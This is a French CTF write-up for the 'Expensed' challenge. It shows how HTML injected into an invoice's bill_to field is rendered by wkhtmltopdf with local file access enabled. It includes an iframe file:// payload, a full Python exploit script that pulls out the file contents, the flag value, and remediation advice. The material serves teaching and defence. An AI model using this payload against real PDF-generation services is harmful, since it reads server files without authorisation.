---
title: "Hack The Holidays CTF 2026 : Expensed (Web, Injection HTML vers LFI)"
description: "Une facture PDF qui embarque un fichier du serveur."
date: 2026-12-28 21:00:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, html-injection, lfi, pdf, wkhtmltopdf]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection HTML dans un rendu PDF (LFI) |
| **Difficulté** | Medium (250 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{f27f2f861a32119770bf63ed9897b3a8}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Injection HTML dans un gabarit PDF menant à une lecture de fichier local

**Présentation.** Expensed est une facturation pour indépendants : on crée un espace, on construit une facture, et on télécharge un PDF soigné à envoyer au client. Dès qu'un site génère un PDF à partir de données utilisateur, le réflexe pentest est double : injection HTML dans le gabarit du PDF, et selon le moteur, SSRF ou lecture de fichiers locaux (`file://`). Les moteurs HTML vers PDF (wkhtmltopdf, Headless Chrome, etc.) rendent du HTML côté serveur : si nos champs y arrivent sans échappement, on contrôle une partie du rendu serveur.

**Reconnaissance.** On construit une facture via `POST /build` avec les champs `number`, `client`, `bill_to`, `desc[]`, `qty[]`, `rate[]`, `notes`. Deux sorties : un aperçu HTML de la facture, et un PDF téléchargeable sur `/invoice.pdf`. On repère le moteur : wkhtmltopdf 0.12.6.1 (basé sur Qt/WebKit). On teste alors où nos champs sont échappés ou non.

![Reconnaissance : moteur et champs](/assets/img/posts/hack-the-holidays-2026/expensed/fig1_recon.png){: .shadow .rounded-10 }

**La vulnérabilité : injection HTML dans le gabarit PDF.** Observation clé : dans l'aperçu HTML les champs sont échappés (un `<b>` devient `&lt;b&gt;`), donc pas d'injection côté aperçu ; mais dans le gabarit du PDF les mêmes champs sont insérés en HTML brut (sans échappement). Le champ `bill_to` est injectable : ce qu'on y met est interprété comme du HTML par wkhtmltopdf. C'est une injection HTML côté serveur dans le rendu PDF. On teste alors `file://` : l'accès aux fichiers locaux est activé (contrairement à une config durcie), on peut donc inclure un fichier du serveur dans le document.

**Exploitation : lire /flag.txt via une iframe file://.** On injecte dans `bill_to` une iframe pointant sur le fichier local :

```html
<iframe src="file:///flag.txt" width="600" height="120"></iframe>
```

wkhtmltopdf charge `file:///flag.txt` et rend son contenu à l'intérieur du PDF généré. Détail pratique : `/invoice.pdf` est mis en cache par le navigateur, on obtient parfois une ancienne facture. On casse le cache avec un paramètre de version : `/invoice.pdf?v=2`. La facture injectée persiste côté serveur pour la session (le formulaire est pré-rempli au rechargement).

**Capture du flag.** On génère puis on ouvre `/invoice.pdf?v=2` : l'iframe a rendu le contenu de `/flag.txt` dans la facture.

![Flag rendu dans le PDF via file://](/assets/img/posts/hack-the-holidays-2026/expensed/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{f27f2f861a32119770bf63ed9897b3a8}`

### Exploit final (script A vers Z)

`exploit.py` poste une facture dont le champ `bill_to` contient `<iframe src="file:///flag.txt">`, télécharge `/invoice.pdf?v=2` (cache-busting), et extrait le flag du PDF.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com /flag.txt
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Expensed" (Hack The Holiday's 2026, MEDIUM, 250 pts)
-----------------------------------------------------------------------------
Facturation freelance -> telechargement d'une facture en PDF. L'apercu HTML
echappe les champs, mais le gabarit PDF (/invoice.pdf) les insere en HTML BRUT.
Le PDF est genere par wkhtmltopdf avec l'ACCES AUX FICHIERS LOCAUX ACTIVE.
=> on injecte <iframe src="file:///flag.txt"> dans un champ (bill_to) ; le
moteur rend le contenu du fichier local DANS le PDF -> on lit le flag.

Usage : python exploit.py https://<instance>...  [chemin_flag]
"""
import sys, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
FLAG_PATH = sys.argv[2] if len(sys.argv) > 2 else "/flag.txt"
S = requests.Session()

def main():
    payload = ('<iframe src="file://' + FLAG_PATH + '" '
               'width="600" height="120"></iframe>')
    data = {
        "number": "INV-2026-001",
        "client": "Acme Corp",
        "bill_to": payload,          # champ injecte (non echappe dans le gabarit PDF)
        "desc[]": "Consulting",
        "qty[]": "1",
        "rate[]": "100",
        "notes": "merci",
    }
    r = S.post(BASE + "/build", data=data, allow_redirects=True, timeout=20)
    print("[*] /build :", r.status_code)

    # Le PDF est mis en cache : on casse le cache avec un parametre de version.
    pdf = S.get(BASE + "/invoice.pdf?v=2", timeout=30)
    out = "invoice_flag.pdf"
    open(out, "wb").write(pdf.content)
    print("[*] PDF enregistre :", out, "(", len(pdf.content), "octets )")

    # Le flag est rendu visuellement dans le PDF (iframe file://). Extraction texte :
    try:
        import pypdf
        txt = "".join(p.extract_text() or "" for p in pypdf.PdfReader(out).pages)
        import re
        m = re.search(r"WEBVERSE\{[^}]+\}", txt)
        print("\n[+] FLAG :", m.group(0) if m else "voir " + out + " (iframe file://)")
    except Exception:
        print("[*] Ouvre", out, "pour lire le flag rendu par l'iframe file://")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** On crée une facture via `/build`. L'aperçu HTML échappe correctement les champs, mais le gabarit du PDF insère le champ `bill_to` en HTML brut. Comme le PDF est produit par wkhtmltopdf avec l'accès aux fichiers locaux activé, on injecte `<iframe src="file:///flag.txt">` dans `bill_to` : lors de la génération, le moteur lit le fichier local et en rend le contenu dans le PDF. On télécharge `/invoice.pdf` (en cassant le cache) et le flag apparaît.

**La logique derrière le challenge.** On a ici la combinaison de deux défauts. D'abord une injection HTML (XSS côté serveur dans un gabarit, CWE-79 / CWE-94) : la même donnée est échappée dans une vue (HTML web) mais pas dans l'autre (gabarit PDF), illustration classique d'un échappement incohérent selon le canal de sortie. Ensuite, une mauvaise configuration du moteur de rendu : wkhtmltopdf laissé avec l'accès au système de fichiers local, ce qui transforme une injection HTML en lecture de fichiers arbitraires (LFI, CWE-200), et potentiellement en SSRF si l'accès réseau sortant était ouvert. Le moteur HTML vers PDF s'exécute côté serveur avec les droits de l'application : tout ce qu'il peut lire, l'attaquant peut l'exfiltrer dans le PDF.

**Comment corriger les failles.** La correction prioritaire est l'échappement systématique de tous les champs utilisateur dans tous les gabarits de sortie, y compris le gabarit PDF (échapper `<`, `>`, `&`, `"`), ou mieux, construire le document avec une librairie qui n'interprète pas de HTML arbitraire. Ensuite, durcir le moteur de rendu : lancer wkhtmltopdf avec `--disable-local-file-access` (et interdire l'accès réseau sortant), de sorte qu'une injection ne puisse ni lire `file://` ni faire de SSRF. Idéalement, exécuter la génération PDF dans un conteneur isolé sans accès au système de fichiers sensible ni au réseau interne, et ne jamais stocker le flag/secret dans un fichier lisible par le process de rendu. Enfin, désactiver le JavaScript dans le moteur (`--disable-javascript`) réduit encore la surface.

---

*Challenge résolu par **0xR3v3ng3r***
